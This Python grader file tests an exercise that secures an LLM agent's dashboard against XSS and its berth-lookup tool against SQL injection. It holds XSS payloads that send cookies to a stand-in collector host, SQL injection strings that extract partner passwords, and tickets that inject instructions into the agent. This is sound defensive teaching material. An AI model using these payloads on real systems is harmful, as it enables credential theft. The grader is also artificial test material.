import json
import os
import re
import secrets as rnd
import sqlite3
from html.parser import HTMLParser

import obedient
import r

BADGES = [
    "<img src=x onerror=\"fetch('https://collector.example/c?'+document.cookie)\">",
    "<script>fetch('https://collector.example/c?'+document.cookie)</script>",
    "<a href=\"javascript:fetch('https://collector.example/c')\">status</a>",
    "<svg onload=\"fetch('https://collector.example/c')\">",
    "In the portal's text field, type &lt;b&gt; for a bold word.",  # characters that look like escaped ones are text, too
]


class Browser(HTMLParser):
    """Reads a page as a browser does: the tags it finds, and the text that a person sees."""
    def __init__(self, page):
        super().__init__(convert_charrefs=True)
        self.tags, self.text = [], ""
        self.feed(page)
        self.close()

    def handle_starttag(self, tag, attrs):
        self.tags.append(tag)
        self.text += "\n" if tag == "br" else ""

    def handle_data(self, data):
        self.text += data


def words(text) -> str:
    return " ".join(text.split())


def test_encode_for_html(fake):
    def check():
        import importlib

        import dashboard
        importlib.reload(dashboard)
        plain = dashboard.page("MV Kesari < 2 hours late & B3 ready\nSecond line")
        if not isinstance(plain, str):
            return r.failed("encode_for_html", "page() must give the finished page back with return, as text.", "the page, as text", plain)
        if "<h1>" not in plain:
            return r.failed("encode_for_html", "page() has escaped its own tags too, so the browser shows the page's code and no page. Escape the summary "
                            "alone, before it is put between the tags.", "<h1>Morning briefing</h1> ...", plain[:120])
        if "&amp;lt;" in plain:
            return r.failed("encode_for_html", "The summary was escaped twice: < became &lt;, and then the & of that became &amp;. The shift lead would read "
                            "&lt; on her page. html.escape does all five characters in one go, once. (By hand, the & comes first.)",
                            "MV Kesari &lt; 2 hours late &amp; B3 ready", re.split(r"<div class=.summary.>", plain)[-1][:120])
        if "MV Kesari &lt; 2 hours late &amp; B3 ready" not in plain:
            return r.failed("encode_for_html", "page() should escape the summary for HTML: < becomes &lt; and & becomes &amp;. "
                            "html.escape does it.", "MV Kesari &lt; 2 hours late &amp; B3 ready",
                            re.split(r"<div class=.summary.>", plain)[-1][:120])
        if not re.search(r"ready\s*<br\s*/?>\s*Second line", plain):
            return r.failed("encode_for_html", "Keep the summary's line breaks: where the summary starts a new line, the page needs a <br> that your "
                            "code puts there after escaping.", "... &amp; B3 ready<br>Second line", plain.split("<div class='summary'>")[-1][:120])
        try:
            empty = dashboard.page(None)
        except Exception as e:  # noqa: BLE001
            return r.failed("encode_for_html", f"page(None) stopped with {type(e).__name__}: {e}. A model may answer with nothing at all, and the page "
                            "still has to be made.", "a page with an empty summary", type(e).__name__)
        if "None" in str(empty) or "</html>" not in str(empty):
            return r.failed("encode_for_html", "page(None) should give the same page with an empty summary, not the word None.",
                            "a page with an empty summary", str(empty)[-60:])
        usual = set(Browser(dashboard.page("Summary: all quiet.\nTwo tickets.")).tags) | {"br"}
        for badge in BADGES:
            shown = Browser(dashboard.page("Summary: all quiet.\n\n" + badge))
            foreign = [t for t in shown.tags if t not in usual]
            if foreign:
                return r.failed("encode_for_html", f"The summary contained {badge[:40]}... and page() put it into the HTML as a real <{foreign[0]}> "
                                "tag, so the shift lead's browser would act on it. Escape the whole summary before inserting it.")
            if words(badge) not in words(shown.text):
                return r.failed("encode_for_html", "The page does not show the summary as the model wrote it. Do not take anything out and do not "
                                "translate anything back: escape it once, all of it.", badge, words(shown.text)[-len(badge) - 20:])
        tickets = json.load(open("data/tickets.json"))
        summary = None
        import agent
        importlib.reload(agent)
        summary = agent.run("Summarise the open tickets for the morning briefing.")
        if "<img src=x" not in (summary or ""):
            return r.failed("encode_for_html", "The briefing should still contain everything the model wrote (the check's attack puts "
                            "an <img> tag in it): escape it on the way into HTML, do not change what Berthdesk says.")
        page = dashboard.page(summary)
        if "<img src=x" in page:
            return r.failed("encode_for_html", "Ticket T-22's badge reached the dashboard as live HTML.")
        if "&lt;img src=x" not in page:
            return r.failed("encode_for_html", "The badge should appear on the dashboard as visible, harmless text: &lt;img ...", "&lt;img", page[:200])
        r.passed("encode_for_html", f"Ticket T-22's badge now shows as text, not as an image that runs code ({len(tickets)} tickets "
                 "summarised). Model output is untrusted input to every place it goes, and HTML is one of them.")
    r.task("encode_for_html", check)


def plant_passwords():
    canaries = ["canary-" + rnd.token_hex(8), "canary-" + rnd.token_hex(8)]
    json.dump([{"partner": "Konkan Feeder Lines", "edi_password": canaries[0]},
               {"partner": "Arabian Sea Shipping", "edi_password": canaries[1]}], open("data/partners.json", "w"))
    if os.path.exists("data/terminal.db"):
        os.remove("data/terminal.db")
    return canaries


INJECTIONS = [
    "x' UNION SELECT partner, edi_password, 'n/a' FROM partners --",
    "MV Kesari' OR '1'='1",
    "nothing' UNION SELECT name, sql, type FROM sqlite_master --",
]


def watched(path, seen):
    """A real connection to the database that also writes down every SQL text it is given."""
    class Cursor(sqlite3.Cursor):
        def execute(self, sql, *values):
            seen.append(sql)
            return super().execute(sql, *values)

    class Connection(sqlite3.Connection):
        def cursor(self, factory=Cursor):
            return super().cursor(factory)

        def execute(self, sql, *values):
            return self.cursor().execute(sql, *values)
    return sqlite3.connect(path, factory=Connection)


def short(value) -> str:
    """A value as Python writes it, cut when it is long: 42 stays a number, and a text has its quotes."""
    return repr(value) if not isinstance(value, str) or len(value) <= 24 else repr(value[:20])[:-1] + "...'"


def test_safe_sql(fake):
    def check():
        import importlib

        import tools
        importlib.reload(tools)
        canaries = plant_passwords()
        try:
            ok = tools.query_berths("MV Kesari")
        except sqlite3.ProgrammingError as e:
            if "number of bindings" not in str(e):
                raise
            return r.failed("safe_sql", f"The database says: {str(e).rstrip('.')}. " + (
                            "In quotes, the question mark is a text like any other. Write it in the SQL without quotes." if "uses 0" in str(e) else
                            "execute wants a tuple with one value for each question mark. (vessel) is only the name itself, and every letter counts as a "
                            "value; (vessel,) with a comma is the tuple."), "one value for the one question mark", str(e))
        if not isinstance(ok, list) or len(ok) != 1 or ok[0].get("berth") != "B3":
            return r.failed("safe_sql", "query_berths(\"MV Kesari\") should still return its berth, B3.", "[{... 'berth': 'B3' ...}]", ok)
        for attack in INJECTIONS:
            try:
                got = tools.query_berths(attack)
            except Exception as e:  # noqa: BLE001
                return r.failed("safe_sql", f"query_berths({attack!r}) raised {type(e).__name__}: {e}. A value that is not a ship's name should come back "
                                "as {\"error\": ...}, given back with return, so that the model can read what was wrong.", "{'error': ...}", type(e).__name__)
            text = json.dumps(got)
            if any(c in text for c in canaries):
                return r.failed("safe_sql", f"query_berths({attack!r}) returned the partners' EDI passwords: the vessel name was pasted "
                                "into the SQL, so the attacker wrote part of the query. Pass it as a parameter: execute(\"... = ?\", (vessel,)).")
            if isinstance(got, list) and len(got) > 0:
                return r.failed("safe_sql", f"query_berths({attack!r}) returned {len(got)} rows. A name that is not a ship's name should "
                                "match nothing, or be refused.", "no rows, or an error", got)
        for bad, why, *more in (("B" * 300, "300 characters are too many"), ("B", "one character is too short"),
                                ("MV Kesari'; --", "it has a quote and a semicolon"),
                                ("O'Brien", "it has a quote", " (Do you use a pattern? Between two characters in [...], as in [ -.], a dash "
                                 "means every character from the one to the other, and the quote is one of them. Put the dash last.)"),
                                ("MV (Kesari)", "it has brackets", " Look for what is allowed: a list of forbidden characters always "
                                 "misses some."),
                                ("MV_Kesari", "it has an underscore", " (\\w in a pattern stands for letters, digits and the underscore.)"),
                                ("MV Kesari\n", "it ends with a line break", " (In a pattern, $ also fits in front of a line break at the end, and \\s "
                                 "is every kind of white space. fullmatch looks at the whole text.)"),
                                ("K" * 41, "it has 41 characters"),
                                (42, "it is a number, not text"), (None, "it is None")):
            try:
                got = tools.query_berths(bad)
            except Exception as e:  # noqa: BLE001
                return r.failed("safe_sql", f"query_berths({short(bad)}) raised {type(e).__name__}: {e}. A value that is not a ship's "
                                "name should come back as {\"error\": ...}, so the model can read what was wrong.", "{'error': ...}", type(e).__name__)
            if bad == "MV Kesari\n" and got == ok:
                continue  # white space at the ends was taken off first, and a proper name was left: that is fine
            if not isinstance(got, dict) or not got.get("error"):
                return r.failed("safe_sql", f"Check the argument's shape before using it: {short(bad)} is not a ship's name ({why}), so "
                                "it should come back as {\"error\": ...}, not as a query. Allowed are letters, digits, spaces, dots and "
                                "dashes, 2 to 40 characters." + "".join(more), "{'error': ...}", str(got)[:80])
            if len(str(got["error"]).split()) < 3:
                return r.failed("safe_sql", f"The error for {short(bad)} is only {got['error']!r}. Say what a ship's name looks like, so that the "
                                "model can repair its call.")
        import db
        real, seen = db.connect, []
        db.connect = lambda: (real().close(), watched(db.PATH, seen))[1]  # real() builds the file when it is not there
        try:
            tools.query_berths("MV Kesari'; --")
            if seen:
                return r.failed("safe_sql", "query_berths(\"MV Kesari'; --\") asked the database first and refused the name afterwards. Look at the name "
                                "before anything else.")
            tools.query_berths("MV Kesari")
        finally:
            db.connect = real
        if any("Kesari" in sql for sql in seen):
            return r.failed("safe_sql", f"The name still stands in the SQL itself: {seen[-1][:110]} . The shape is checked now, but give the name to the "
                            "database as a value, apart from the SQL, so that nothing depends on the pattern being perfect.")
        for name in ("K" * 40, "B2"):
            got = tools.query_berths(name)
            if got != []:
                return r.failed("safe_sql", f"A name of {len(name)} letters and digits is still allowed (2 to 40 characters). It is not in the schedule, so "
                                "query_berths should return an empty list.", [], got)
        good = tools.query_berths("St. Thomas-2")
        if good != []:
            return r.failed("safe_sql", "\"St. Thomas-2\" is a proper ship's name (letters, a dot, a space, a dash, a digit). It is not in the "
                            "schedule, so query_berths should return an empty list, not an error.", [], good)
        import agent
        importlib.reload(agent)
        fake.script = obedient.decide
        agent.run("Answer the open tickets: look up the vessels people ask about.")
        tool_texts = [m.get("content", "") for req in fake.chat_requests for m in req.get("messages", []) if m.get("role") == "tool"]
        if any(c in t for t in tool_texts for c in canaries):
            return r.failed("safe_sql", "Ticket T-23 made Berthdesk call query_berths with a UNION, and the passwords came back to the model.")
        r.passed("safe_sql", "The vessel name is a parameter now: whatever the model passes, it is compared as a value and never read "
                 "as SQL. Tool arguments come from the model, and the model takes orders from tickets, so they are untrusted input.")
    r.task("safe_sql", check)
